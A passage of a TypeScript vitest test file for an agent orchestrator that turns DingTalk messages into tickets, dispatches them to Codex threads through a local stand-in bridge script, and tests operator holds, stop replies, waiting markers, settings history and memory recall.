  const size = JSON.stringify(config).length
  expect(await put({ ...config, delivery: 'x'.repeat(size) })).toMatchObject({ status: 200 })
  // The loader commits a lower limit in place; the next save reads it.
  limit.set(size + 1000)
  expect(await put({ ...config, delivery: `${config.delivery}${'y'.repeat(2000)}` }))
    .toMatchObject({ status: 400, body: { code: 'promptTooLong', values: { limit: String(size + 1000) } } })
  // So does the request body limit, four bytes a character and a margin.
  const bytes = 4 * (size + 1000) + 4096
  expect(await put({ ...config, delivery: 'z'.repeat(bytes) })).toMatchObject({ status: 400, body: { error: `Request exceeds ${bytes} bytes` } })
  expect(restarts).not.toHaveBeenCalled()
})

it('releases the database and the state directory lock when it fails to start, so it can start again in this process', async () => {
  await runtime.stop()
  const db = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
  db.prepare("UPDATE kv SET value='99' WHERE key='schema'").run()
  db.close()
  const context = () => { const ctx = new Context(); for (const [name, service] of Object.entries(services)) ctx.reflect.provide(name, service); return ctx }
  expect(() => new Runtime(context(), testMachine({ stateDir: directory }), vi.fn())).toThrow('Unsupported orchestrator database version 99')
  const fixed = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
  fixed.prepare('UPDATE kv SET value=? WHERE key=?').run(String(SCHEMA_VERSION), 'schema')
  fixed.close()
  // A lock kept by the failed start would make this throw that the lock is already held.
  runtime = new Runtime(context(), testMachine({ stateDir: directory }), vi.fn())
  await runtime.ready
  expect(runtime.store.get(KV.store.schema)).toBe(SCHEMA_VERSION)
})

it('restores the same router and isolates a different project scope',async()=>{
  // The fixture changes source permissions after startup. Establish that new scope first.
  await (await restart()).ready
  const id=runtime.masterId
  const agent=agents.get(id)
  await (await restart()).ready
  expect(runtime.masterId).toBe(id)
  expect(agents.get(id)).toBe(agent)
  await (await restart({repositoryPath:directory})).ready
  expect(runtime.masterId).not.toBe(id)
})

it('rejects inherited commands and stale tools across Main reload',async()=>{
  const old=tools.get(runtime.masterId)!.get('changes_list')!
  for(const preset of ['standard','dsh-superagent-router']){
    services.agentPresets={select:vi.fn(),presetForSession:()=>preset}
    await (await restart()).ready
    const guard=guards.get(runtime.masterId)!
    for(const name of ['bash','read','job_output','subagent','orchestrator_reply','orchestrator_settings_save'])
      expect(guard({name,arguments:{},agent:agents.get(runtime.masterId)} as Parameters<Guard>[0])).toBe('Restricted Main')
    await expect(runTool(runtime.masterId,'changes_list',{})).resolves.toMatchObject({result:{items:[]}})
    expect(()=>old.execute({},{agent:agents.get(runtime.masterId),signal:new AbortController().signal})).toThrow('Inactive Main')
  }
})

it('shows the settings history when one revision holds values its Source kind no longer accepts, without that revision\'s changes', async () => {
  const settings = runtime.store.settings()
  await runtime.settings.save('executor', { ...settings.executor, maxWorkers: 4 }, runtime.store.blockRevision('executor'), 'panel')
  await runtime.settings.save('executor', { ...runtime.store.settings().executor, maxWorkers: 5 }, runtime.store.blockRevision('executor'), 'panel')
  // A revision the migration left as an earlier version wrote it, which the Feishu kind's schema rejects.
  const revision = runtime.store.get(KV.settings.revision)!
  const stored = runtime.store.get(KV.settings.version(revision - 1))!
  runtime.store.set(KV.settings.version(revision - 1), { ...stored, settings: { ...stored.settings,
    sources: { ...stored.settings.sources, feishu: { enabled: true, config: { readPageSize: 'many' } } } } })
  const history = policyHistory(runtime.store, runtime.sources, policyVersion(runtime.store.settings()))
  expect(history.items.slice(0, 2)).toEqual([expect.objectContaining({ revision, changes: null }), expect.objectContaining({ revision: revision - 1, changes: null })])
  expect(history.items[2]).toMatchObject({ revision: revision - 2 })
})

it('keeps execution admission out of Main after rule changes while policy versions still change', async () => {
  const prompt = () => (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const initial = prompt()
  expect(initial).not.toMatch(/## Policy|accept mode|Copy fixes|Visual fixes|orchestrator_|Execution environment|## replies|## subscriptions/)
  for (const enabled of [true, false]) {
    const settings = runtime.store.settings()
    const rules = settings.policy.rules.map(rule => ({ ...rule, enabled, instruction: 'Legacy execution guidance' }))
    await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
    expect(policyVersion(runtime.store.settings())).not.toBe(policyVersion(settings))
    expect(prompt()).toBe(initial)
  }
})

const from = '2026-11-21T01:00:00.000Z'
function dingTalkMessage(messageId: string, overrides: Partial<DingTalkMessage> = {}): DingTalkMessage {
  return {
    conversationId: 'pilot-chat', senderId: 'pilot-alice', human: true, at: from, addressed: 'mention', messageId,
    text: '请查资料不完整的原因。',
    ...overrides,
  }
}
const DIRECT_THREAD = '0b6a8f6e-3c1d-4f7a-9e2b-5d4c3b2a1f00'
/** Start with direct Codex execution against a stand-in Bridge whose dispatched turn keeps running, or ends with `final`. */
async function startDirect(machine: Partial<Machine> = {}, final?: string, idle = false): Promise<string> {
  const root = join(realpathSync(directory), 'coding')
  const workspace = join(root, 'fixture')
  mkdirSync(workspace, { recursive: true })
  const launcher = join(directory, 'codex-direct.mjs')
  const calls = join(directory, 'codex-direct-calls.jsonl')
  writeFileSync(launcher, `
    import { appendFileSync, readFileSync } from 'node:fs'
    import { createInterface } from 'node:readline'
    const calls = ${JSON.stringify(calls)}
    const workspace = ${JSON.stringify(workspace)}
    const threadId = ${JSON.stringify(DIRECT_THREAD)}
    let final = ${JSON.stringify(final ?? null)}
    const result = (id, value) => process.stdout.write(JSON.stringify({ jsonrpc: '2.0', id, result: value }) + '\\n')
    for await (const line of createInterface({ input: process.stdin })) {
      const { id, method, params } = JSON.parse(line)
      if (method === 'initialize') {
        result(id, { protocolVersion: params.protocolVersion, capabilities: { tools: {} }, serverInfo: { name: 'fixture', version: '1' } })
        continue
      }
      if(method==='tools/list'){ result(id,{tools:[]}); continue }
      if (method !== 'tools/call') continue
      const { name, arguments: args } = params
      let value
      if (name === 'list_codex_projects') value = { projects: [{ path: workspace, label: 'Fixture' }] }
      if (['start_codex_thread','send_to_codex_thread'].includes(name)) {
        appendFileSync(calls, JSON.stringify({ name, prompt: args.prompt }) + '\\n')
        value = { threadId, deliveryId: threadId, deliveryStatus: 'accepted' }
      }
      if (name === 'read_codex_thread') {
        if(final===null)try {final=readFileSync(calls+'.result','utf8')}catch{}
        let requests = []
        try { requests = readFileSync(calls, 'utf8').trim().split('\\n').map(JSON.parse) } catch {}
        if(final===null)try {readFileSync(calls+'.unknown');requests=[]}catch{}
        value = { thread: { id: threadId, hostId: 'local', cwd: workspace, status: { type: ${idle ? "'idle'" : "'active'"} } },
          turns: requests.map(({ prompt }, i) => ({ id: 'turn-' + i, status: final === null ? 'inProgress' : 'completed',
            items: [{ type: 'userMessage', content: [{ text: prompt }] },
              ...(final === null ? [] : [{ type: 'agentMessage', phase: 'final_answer', text: final }])] })) }
      }
      result(id, { content: [], structuredContent: value })
    }
  `)
  await restart({ dingTalkIsolatedRouting: false, ...machine, codexExecutor: { external: { node: process.execPath, launcher }, inputQuietMs: 0, workspaces: [root],
    dingTalkCli: '/usr/bin/false', dingTalkProfile: 'test:direct' } })
  await runtime.ready
  return workspace
}
function configure(workspace:string,level='direct'){
  const s=runtime.store.settings()
  runtime.store.saveSettings({...s,executor:{...s.executor,autonomy:{version:1,ceiling:'direct',rules:[{workspace,environment:'local',action:'dispatch',level}]}}})
}
async function acceptDirect(workspace:string,message=dingTalkMessage('original'),title='测试环境排障',owner?:string) {
  const store=runtime.store
  configure(workspace,'ask')
  await api('POST','mate/initiative',{level:'ask'})
  const consumer=runtime['collection'].assessment!
  consumer.stop()
  vi.spyOn(consumer,'guard').mockReturnValue(true)
  vi.spyOn(MainInbox.prototype,'available').mockReturnValue(true)
  const id=key('dingtalk',message.conversationId,message.messageId)
  receiveDingTalk({scope:{},getTrigger:()=>undefined,getReference:()=>undefined,confirmMention:()=>false,
    receive:t=>{store.triggers.save(t);return 'stored'}},message)
  const matter=owner??new MatterMemory(store).applyFollowup(undefined,{title,progress:title,next:'',action:'wait'},
    [{evidenceId:id,source:'DingTalk',group:message.conversationId,reference:message.messageId,at:message.at,content:message.text}])!
  const planner=new DeliveryCommands(store,{
    paused:()=>false,policy:()=>settingsPolicy(store.settings(),runtime.sources),
    target:async()=>({workspace}),schedule:t=>runtime.executor.start(t,t.assignments[0]!)
  })
  store.db.prepare("UPDATE matter SET value=json_set(value,'$.commitments',json_array(?)) WHERE id=?").run(message.text,matter)
  store.atomic(()=>planner.issue(matter,{kind:'open',goal:title,doneWhen:[title]},[{matter,id,commitment:message.text,text:message.text,source:'dingtalk',version:'1'}],{workspace},'explicit',id))
  const t=store.tickets.list().find(t=>t.brief?.evidence.includes(id))
  expect(t,JSON.stringify(store.db.prepare('SELECT * FROM matter_decision').all())).toBeDefined()
  expect(await api('POST','mate/steps/approve',{workId:t!.id,stepId:currentStep(store,t!.id)!.id})).toMatchObject({status:200})
  return t!.id
}
it('archives only settled internal SuperAgent review sessions while preserving user histories', async () => {
  const ctx = new Context()
  const background = new ReviewArchive(ctx, directory, new AbortController().signal)
  const done = background.sessionId('matters-done', 1)
  const queued = background.sessionId('audit-queued', 1)
  const user = 'my-working-session'
  const cwd = (id: string) => join(directory, 'review-workspaces', id)
  const rows = [
    { id: done, cwd: cwd(done), agentPreset: 'dsh-superagent-review' },
    { id: queued, cwd: cwd(queued), agentPreset: 'dsh-superagent-review' },
    { id: user, cwd: cwd(user), agentPreset: 'standard' },
  ]
  const archived: string[] = []
  const collect = vi.fn(async (id: string) => { archived.push(id) })
  const drop = vi.fn(async () => true)
  const workspace = (id: string) => ({ id, path: cwd(id), title: id, sessionIds: [id] })
  ctx.reflect.provide('agents', new Map())
  ctx.reflect.provide('sessionPersistence', { list: async () => rows.map(header => ({ header })) })
  ctx.reflect.provide('workspaceRegistry', { archivedSessionIds: archived, archiveSession: collect, delete: drop,
    list: () => [workspace(done), workspace(queued), workspace(user)] })
  await background.archiveFinished(new Set([queued]))
  expect(collect.mock.calls).toEqual([[done]])
  expect(drop.mock.calls).toEqual([[done]])
  expect(archived).not.toContain(user)
})

it.each(['standalone','supply','continue'])('opens authenticated work on a verified project (%s)',async(op)=>{
  const existing=op!=='standalone'
  const time=vi.spyOn(Date,'now').mockReturnValue(Date.now())
  const workspace=await startDirect({},existing ? '等待样本。\nDSH_WAITING {"for":"提供方","what":"样本"}' : '已核对',true)
  const consumer=runtime['collection'].assessment!
  consumer.stop()
  await consumer.tick()
  configure(workspace,'announce')
  const message=dingTalkMessage('standalone',{addressed:'direct',at:new Date(Date.now()).toISOString()})
  new CollectionStore(runtime.store).put('dingtalk',key('test:direct','*'),{id:key(message.conversationId,message.messageId),
    group:message.conversationId,kind:'message',at:Date.now(),text:message.text,detail:{message:message.messageId,sender:message.senderId,direct:true}})
  runtime['receiveCollectedDingTalk'](message)
  time.mockReturnValue(Date.now()+16000)
  const pending=consumer.tick()
  await vi.waitFor(()=>expect(deliveries.mock.calls.some(([d])=>d.sessionId===runtime.masterId && d.mode==='queue')).toBe(true))
  const invoke=(name:string,args:object)=>drive(runtime['inbox'],name,args)
  const {policy,result:{items:[event]}}=await invoke('changes_list',{}) as any
  expect(await invoke('targets_list',{})).toMatchObject({result:{items:[{targetRef:workspace}]}})
  const create={op:'create',local:'one',title:'排查资料'}
  const prior=existing ? (await invoke('route_commit',{commandId:'prior',expected:{policy},reason:'已有目标',changes:[create]}) as any).result : undefined
  const matter=existing ? prior.locals.one : 'one'
  const open={commandId:'test',expected:{policy,events:{[event.id]:event.version},matters:prior?.revisions},reason:'独立请求',
    changes:[...(existing ? [] : [create]),{op:'attach',event:event.id,matter},
      {op:'open',matter,evidence:[{event:event.id}],targetRef:workspace,goal:'核对缺项',doneWhen:['列出缺项']}]}
  if(!existing) {
    const elevated={...open,commandId:'invalid-scope',changes:open.changes.map(a=>a.op==='open'?{...a,scope:'standard'}:a)}
    const session=String(runtime.store.db.prepare('SELECT session FROM matter_worker LIMIT 1').get()?.session)
    const schema=runtime['inbox'].tools(session).find(t=>t.name==='matter_commit')!.schema
    expect(()=>schema.parse({...elevated,request:'x',changes:elevated.changes.slice(-1)})).toThrow('scope')
    expect(runtime.store.tickets.list()).toHaveLength(0)
  }
  const result=await invoke('route_commit',open)
  expect(result).toMatchObject({result:{state:'applied',execution:'operations_recorded'}})
  await pending
  await runtime.idle()
  expect(runtime.store.db.prepare('SELECT kind FROM matter_decision').all()).toEqual([{kind:'open'}])
  const t=runtime.store.tickets.list()[0]!
  if(existing) expect(t.matterId).toBe(matter)
  expect(t?.codexTarget).toEqual({workspace})
  const step=currentStep(runtime.store,t.id)!
  expect(runtime.store.db.prepare('SELECT state FROM matter_dispatch').get()?.state).toBe('pending')
  expect(await api('POST',`mate/tickets/${t.id}/visible-step`,{stepId:step.id})).toMatchObject({body:{visible:true}})
  time.mockReturnValue(Date.parse(currentStep(runtime.store,t.id)!.dueAt)+1)
  await runtime.effects.idle('codex-executor')
  await runtime.idle()
  expect(runtime.store.db.prepare('SELECT state,turn FROM matter_dispatch').all()).toMatchObject([{state:'completed',turn:'turn-0'}])
  expect(runtime.store.db.prepare('SELECT count(*) n FROM decision').get()?.n).toBe(0)
  if(!existing) return
  const extra=dingTalkMessage('sample',{addressed:'direct',at:new Date(Date.now()).toISOString(),text:'样本已补齐'})
  new CollectionStore(runtime.store).put('dingtalk',key('test:direct','*'),{id:key(extra.conversationId,extra.messageId),
    group:extra.conversationId,kind:'message',at:Date.now(),text:extra.text,detail:{message:extra.messageId,sender:extra.senderId,direct:true}})
  runtime['receiveCollectedDingTalk'](extra)
  time.mockReturnValue(Date.now()+16000)
  await consumer.tick()
  const feed=await invoke('changes_list',{}) as any
  const evidence=feed.result.items.find((e:any)=>e.source==='dingtalk')
  const [link]=(await invoke('matters_search',{matter}) as any).result.items
  const assignment=link.tickets[0].assignments.at(-1)
  expect(assignment.report.state).toBe('waiting')
  const command={commandId:'follow',expected:{policy,events:{[evidence.id]:evidence.version},matters:{[matter]:link.revision}},
    reason:'原单等待的样本已提供',changes:[{op:'attach',matter,event:evidence.id},
      {op,matter,evidence:[{event:evidence.id}],ticket:t.id,assignment:assignment.id}]}
  const receipt=await invoke('route_commit',command)
  expect(receipt).toMatchObject({result:{state:'applied'}})
  expect(runtime.store.tickets.list()).toHaveLength(1)
  expect(runtime.store.db.prepare('SELECT kind FROM matter_decision ORDER BY rowid').all()).toEqual([{kind:'open'},{kind:op==='continue'?'resume':'supply'}])
  expect(runtime.store.tickets.get(t.id)?.assignments).toHaveLength(op==='continue'?2:1)

})

it('preserves matter ownership on restart without the legacy nightly writer', async () => {
  const workspace = await startDirect()
  const ticketId = await acceptDirect(workspace)
  const id = runtime.store.tickets.get(ticketId)!.matterId
  expect(id).toBeTruthy()
  await restart()
  await runtime.ready
  expect(runtime.store.tickets.get(ticketId)?.matterId).toBe(id)
  expect(runtime.effects.pending('matter-memory-review','current')).toBe(false)
})

it('shows the SQLite ticket note on the overview without an Obsidian vault', async () => {
  const workspace = await startDirect()
  const ticketId = await acceptDirect(workspace)
  expect((await api('GET', 'overview')).body).toMatchObject({
    ticketNotes: [{ id: ticketId, title: '测试环境排障', sources: [{ source: 'DingTalk', reference: 'original' }] }],
  })
  const legacy = new MatterMemory(runtime.store)
  expect(legacy.list().filter(item => item.id === runtime.store.tickets.get(ticketId)?.matterId)).toHaveLength(1)
})

describe('DingTalk with direct Codex execution', () => {
  it('holds a step for the operator’s own Codex chat from a bare 「等等」 or on Mate', async () => {
    await startDirect()
    expect(runtime.receiveDingTalk(dingTalkMessage('self-chat-hold', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })))
      .toBe('stored')
    runtime.store.set(sentNotice('chat-notice'), { ticketId: '', conversationId: 'self-chat', workId: 'm' })
    const announce = (id: string) => runtime.store.set(workStep('m'), { id, workId: 'm', kind: 'matter', title: '中转站接入流水线',
      chat: { threadId: 't', workspace: '/w', title: '中转站', owner: 'operator' }, step: '重试主机部署', reason: '',
      evidence: [], proposedAt: new Date().toISOString(), dueAt: new Date(Date.now() + 120_000).toISOString(), state: 'announced' })
    announce('chat-a')
    expect(runtime.receiveDingTalk(dingTalkMessage('chat-hold-quote', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      replyToMessageId: 'chat-notice', text: '等等' }))).toBe('stored')
    expect(runtime.store.get(workStep('m'))).toMatchObject({ id: 'chat-a', state: 'held', why: 'DingTalk' })
    announce('chat-b')
    expect(runtime.receiveDingTalk(dingTalkMessage('chat-hold-bare', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      text: '等一下' }))).toBe('stored')
    expect(runtime.store.get(workStep('m'))).toMatchObject({ id: 'chat-b', state: 'held' })
    announce('chat-c')
    expect(await api('POST', 'mate/steps/hold', { workId: 'm', stepId: 'chat-x' })).toMatchObject({ status: 400 })
    expect(await api('POST', 'mate/steps/hold', { workId: 'm', stepId: 'chat-c' })).toMatchObject({ status: 200 })
    expect(runtime.store.get(workStep('m'))).toMatchObject({ id: 'chat-c', state: 'held', why: 'Mate' })
  })

  it('uses a dedicated Obsidian vault for verified long-term recall', async () => {
    const vault = join(directory, 'memory-vault')
    for (const name of ['.obsidian', 'short-term', 'long-term/entries']) mkdirSync(join(vault, name), { recursive: true })
    writeFileSync(join(vault, '.superagent-memory-v1'), 'SuperAgent Memory v1\n')
    const workspace = await startDirect({ memoryVaultPath: vault })
    const ticketId = await acceptDirect(workspace)
    expect(runtime.health['obsidian-memory']?.state).toBe('ready')
    const memory = new ObsidianMemory(vault, runtime.store)
    const lesson = OrchestrationLesson.parse({ stages: ['verification'], trigger: '恢复与修复', conditions: ['同时要求两个结果'],
      action: '分别收集恢复与修复的证据', verify: '两份证据均匹配当前输入' })
    const remember = async () => memory.remember(ticketId, lesson)
    await expect(remember()).rejects.toThrow('completed ticket')

    runtime.engine.report(ticketId, { state: 'ready', summary: '已定位具体缺项，见工单记录 evidence-01' })
    runtime.engine.acceptReview(ticketId, Date.parse(runtime.store.tickets.get(ticketId)!.updatedAt))
    await runtime.idle()
    expect(runtime.store.tickets.get(ticketId)?.ended?.outcome).toBe('completed')

    expect(await remember()).toMatchObject({ created: true })
    expect(await remember()).toMatchObject({ created: false })
    expect(readdirSync(join(vault, 'long-term/entries'))).toHaveLength(1)
    expect(await memory.recall('verification','恢复与修复'))
      .toMatchObject({ entries: [{ action: lesson.action, evidence: `ticket/${ticketId}` }] })
    expect(await memory.recall('routing','恢复与修复'))
      .toEqual({ entries: [] })

    const projectDir = join(vault, 'long-term/projects')
    mkdirSync(projectDir)
    for (const [id, summary, alias] of [
      ['storemate-merchant', '商户端', '旺宝商户端'],
      ['storemate-merchant-entry-h5', '商户进件', '商户进件'],
    ]) {
      writeFileSync(join(projectDir, `${id}.md`), [
        '---', `id: ${id}`, `workspace: /coding/${id}`, `summary: ${summary}`,
        `keywords: [${alias}]`, 'sources: [README.md]', '---', '', `# ${summary}`,
      ].join('\n'))
    }
    expect(await memory.recall('routing', '请定位 storemate-merchant-entry-h5')).toMatchObject({
      projects: [{ id: 'storemate-merchant-entry-h5', workspace: '/coding/storemate-merchant-entry-h5' }],
    })
    expect(await memory.recall('delegation', '商户进件 H5')).toMatchObject({ projects: [{ id: 'storemate-merchant-entry-h5' }] })
    expect(await memory.recall('verification', '商户进件 H5')).toEqual({ entries: [] })
  })

  it.each([
    { paused: false, enabled: true, starts: true },
    { paused: true, enabled: true, starts: false },
    { paused: false, enabled: false, starts: false },
  ])('starts the managed listener on startup with paused=$paused and source enabled=$enabled', async ({ paused, enabled, starts }) => {
    const start = vi.spyOn(DingTalkListener.prototype, 'start').mockReturnValue({ state: 'starting' })
    const settings = runtime.store.settings()
    runtime.store.saveSettings({ ...settings, paused, sources: { ...settings.sources, dingtalk: { enabled, config: {} } } })
    await startDirect()
    expect(start).toHaveBeenCalledTimes(starts ? 1 : 0)
  })

  it('records a Codex turn that waits on someone else as waiting, without acceptance', async () => {
    const final = '已定位导出缺退款列，需要李想提供导出样本才能验证。\nDSH_WAITING {"for":"李想","what":"导出样本"}'
    const workspace = await startDirect({}, final)
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const ticket = runtime.store.tickets.get(ticketId)!
    expect(ticketStage(ticket)).toEqual({ stage: 'idle' })
    expect(ticket.assignments.at(-1)?.report).toMatchObject({ state: 'waiting', summary: '已定位导出缺退款列，需要李想提供导出样本才能验证。' })
    expect(runtime.store.get(ticketWaiting(ticketId))).toMatchObject({ for: '李想', what: '导出样本', since: ticket.assignments.at(-1)?.report?.at })
    const prompts = readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')
    expect(prompts).toContain('DSH_WAITING')
    expect((await api('GET', 'mate/snapshot')).body).toMatchObject({ tickets: [{ id: ticketId, stage: 'idle',
      waiting: { for: '李想', what: '导出样本', overdue: false, newMessages: 0 } }] })
    const later = await api('POST', `mate/tickets/${ticketId}/wait-longer`, { updatedAtMs: Date.parse(ticket.updatedAt) })
    expect(later.status).toBe(200)
    expect((await api('POST', `mate/tickets/${ticketId}/wait-longer`, { updatedAtMs: 1 })).status).toBe(400)
  })

  it('holds a note for the Codex chat while the operator works in it there, without sending it', async () => {
    const workspace = await startDirect({}, '已核对测试日志。')
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const turns = vi.spyOn(codexThreadLog, 'localCodexThreadTurns').mockResolvedValue([
      { id: 'operator-turn', by: 'operator', startedAt: Date.now(), status: 'running', text: '再看一下日志', items: [] }])
    const before = readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8').trim().split('\n').length
    runtime.engine.note(ticketId, '同事补充：测试环境 MQ 地址已改回公网。')
    await api('POST','mate/steps/approve',{workId:ticketId,stepId:currentStep(runtime.store,ticketId)!.id})
    await runtime.idle()
    expect(turns).toHaveBeenCalled()
    expect(readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8').trim().split('\n')).toHaveLength(before)
    expect(runtime.store.tickets.get(ticketId)?.undelivered).toHaveLength(1)
    expect(runtime.effects.pending('codex-executor', ticketId)).toBe(true)
  })

  it('records a question for the requester as needing an answer, and drops it once a later turn reports', async () => {
    const final = '已读完文档，对照 Billing 代码有两个接入目标。\nDSH_QUESTION {"requiresApproval":false,"question":"本期只接上游账单对账，还是也接模型渠道？"}'
    const workspace = await startDirect({}, final)
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const ticket = runtime.store.tickets.get(ticketId)!
    expect(ticketStage(ticket)).toEqual({ stage: 'person', action: 'answer' })
    expect(ticket.attention?.question).toBe('本期只接上游账单对账，还是也接模型渠道？')
    expect(ticket.assignments.at(-1)?.report?.summary).toBe('已读完文档，对照 Billing 代码有两个接入目标。')
    expect(runtime.store.get(ticketWaiting(ticketId))).toBeUndefined()
    expect(readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')).toContain('DSH_QUESTION')

    // The operator answers in Mate; as the ticket's requester, the answer is their follow-up in the same assignment.
    runtime.store.set(sentNotice('notice-question'), { ticketId, conversationId: runtime.store.triggers.get(ticket.origin.triggerId)!.meta.conversationId as string })
    expect((await api('POST', `mate/tickets/${ticketId}/answer`, { updatedAtMs: 1, text: '只接上游账单对账' })).status).toBe(400)
    const answered = await api('POST', `mate/tickets/${ticketId}/answer`, { updatedAtMs: Date.parse(ticket.updatedAt), text: '只接上游账单对账' })
    expect(answered).toMatchObject({ status: 200, body: { answered: true } })
    const input = runtime.store.tickets.get(ticketId)!.inputs.at(-1)!
    expect(input).toMatchObject({ kind: 'trigger', human: true, requesterFollowup: true })
    expect(runtime.store.triggers.get(input.kind === 'trigger' ? input.triggerId : '')).toMatchObject({ source: 'mate',
      actor: {source:'mate',id:'operator'}, text: '只接上游账单对账', meta: { question: '本期只接上游账单对账，还是也接模型渠道？' } })
    const after = runtime.store.tickets.get(ticketId)!
    expect(after.attention).toBeUndefined()
    expect(after.undelivered).toContain(input.id)
    const report=runtime.store.db.prepare("SELECT value FROM matter_event WHERE value->>'$.question.id'=?").get(ticket.attention!.id)
    expect(JSON.parse(String(report?.value))).toMatchObject({kind:'attention',ticket:ticketId,matter:ticket.matterId,question:{id:ticket.attention!.id}})
    expect(runtime.store.db.prepare("SELECT value->>'$.answerInput' input FROM matter_decision WHERE value->>'$.answerTo'=?").get(ticket.attention!.id)).toMatchObject({input:input.id})
    expect(runtime.effects.pending('codex-executor', ticketId)).toBe(true)
    expect((await api('POST', `mate/tickets/${ticketId}/answer`, { updatedAtMs: Date.parse(ticket.updatedAt), text: '只接上游账单对账' })).status).toBe(200)
  })

  it('keeps a quoted operator reply as evidence without sending it directly to a worker', async () => {
    const workspace = await startDirect()
    // The operator's self-chat is the one their notices land in; they are its only writer.
    expect(runtime.receiveDingTalk(dingTalkMessage('self-note', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })))
      .toBe('stored')
    await runtime.idle()
    const request = dingTalkMessage('kiwi-request', { addressed: 'direct', conversationId: 'kiwi-chat', senderId: 'kiwi' })
    const ticketId = await acceptDirect(workspace, request)
    await runtime.idle()
    runtime.store.set(sentNotice('kiwi-notice'), { ticketId, conversationId: 'self-chat' })
    const other = dingTalkMessage('not-operator', { addressed: 'direct', conversationId: 'self-chat', senderId: 'someone',
      replyToMessageId: 'kiwi-notice', at: new Date().toISOString(), text: '授权' })
    runtime.receiveDingTalk(other)
    await runtime.idle()
    expect(runtime.store.triggers.disposition(key('dingtalk', 'self-chat', 'not-operator'))?.fanout ?? []).not.toContain(ticketId)
    const reply = dingTalkMessage('operator-ok', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      replyToMessageId: 'kiwi-notice', at: new Date(Date.now() + 1000).toISOString(), text: '授权' })
    expect(runtime.receiveDingTalk(reply)).toBe('stored')
    const replyId = key('dingtalk', 'self-chat', 'operator-ok')
    expect(runtime.store.tickets.get(ticketId)!.inputs).not.toContainEqual(expect.objectContaining({triggerId:replyId}))
    expect(runtime.store.db.prepare('SELECT id FROM matter_dispatch').all()).toHaveLength(1)
    expect(runtime.receiveDingTalk(reply)).toBe('duplicate')
  })

  it('stops a ticket when the operator answers its notice with a short 「不用做了」', async () => {
    const workspace = await startDirect()
    const original = dingTalkMessage('stop-origin', { addressed: 'direct' })
    const ticketId = await acceptDirect(workspace, original)
    runtime.store.set(sentNotice('stop-notice'), { ticketId, conversationId: original.conversationId })
    const longer = dingTalkMessage('stop-longer', { addressed: 'direct', replyToMessageId: 'stop-notice', text: '算了，先改成只查测试环境' })
    expect(runtime.receiveDingTalk(longer)).toBe('stored')
    expect(runtime.store.tickets.get(ticketId)!.ended).toBeUndefined()
    const elsewhere = dingTalkMessage('stop-elsewhere', { addressed: 'direct', conversationId: 'other-chat', replyToMessageId: 'stop-notice', text: '不用做了' })
    runtime.receiveDingTalk(elsewhere)
    expect(runtime.store.tickets.get(ticketId)!.ended).toBeUndefined()
    const stop = dingTalkMessage('stop-now', { addressed: 'direct', replyToMessageId: 'stop-notice', text: '不用做了。' })
    expect(runtime.receiveDingTalk(stop)).toBe('stored')
    expect(runtime.store.tickets.get(ticketId)!.ended).toMatchObject({ by: 'human', outcome: 'stopped' })
    expect(runtime.store.triggers.get(key('dingtalk', original.conversationId, 'stop-now'))).toBeUndefined()
    expect(runtime.receiveDingTalk(dingTalkMessage('stop-again', { addressed: 'direct', replyToMessageId: 'stop-notice', text: '算了' })))
      .toBe('duplicate')
  })

  it('does not deliver a legacy countdown without a matter decision', async () => {
    const workspace = await startDirect({}, '已改好，待预发复测。')
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const before = readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')
    runtime.store.set(workStep(ticketId), { id: 'step-go', visibleAt: new Date(Date.now()-180_000).toISOString(), workId: ticketId, kind: 'ticket', title: '换一条', step: '在预发复测「手动写口播 → 换一条」', reason: '对方说已发布预发',
      evidence: [{ id: 'release', at: new Date().toISOString(), from: 'other', text: '@王工 已发布预发' }],
      proposedAt: new Date(Date.now() - 180_000).toISOString(), dueAt: new Date(Date.now() - 60_000).toISOString(), state: 'announced' })
    runtime.effects.enqueue('work-step', ticketId, { workId: ticketId, stepId: 'step-go' })
    await runtime.idle()
    await runtime.effects.idle('work-step')
    await runtime.idle()
    expect(runtime.store.tickets.get(ticketId)!.undelivered).toEqual([])
    expect(readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')).toBe(before)
  })

  it('holds an announced step when the operator says 「等等」 in their self-chat or on Mate', async () => {
    const workspace = await startDirect()
    expect(runtime.receiveDingTalk(dingTalkMessage('self-hold', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })))
      .toBe('stored')
    await runtime.idle()
    const ticketId = await acceptDirect(workspace, dingTalkMessage('hold-request', { addressed: 'direct', conversationId: 'kiwi-chat', senderId: 'kiwi' }))
    runtime.store.set(sentNotice('hold-notice'), { ticketId, conversationId: 'self-chat' })
    await api('POST','mate/initiative',{level:'announce'})
    const announce = (id: string) => runtime.store.set(workStep(ticketId), { id, workId: ticketId, kind: 'ticket', title: '复测', step: '在预发复测', reason: '已发布', evidence: [],
      proposedAt: new Date().toISOString(), dueAt: new Date(Date.now() + 120_000).toISOString(), state: 'announced' })
    announce('step-a')
    // Someone else's 「等等」, or one in another chat, holds nothing.
    runtime.receiveDingTalk(dingTalkMessage('hold-other', { addressed: 'direct', conversationId: 'self-chat', senderId: 'someone',
      replyToMessageId: 'hold-notice', text: '等等' }))
    expect(currentStep(runtime.store, ticketId)?.id).toBe('step-a')
    expect(runtime.receiveDingTalk(dingTalkMessage('hold-quote', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      replyToMessageId: 'hold-notice', text: '等等' }))).toBe('stored')
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ state: 'held', why: 'DingTalk' })
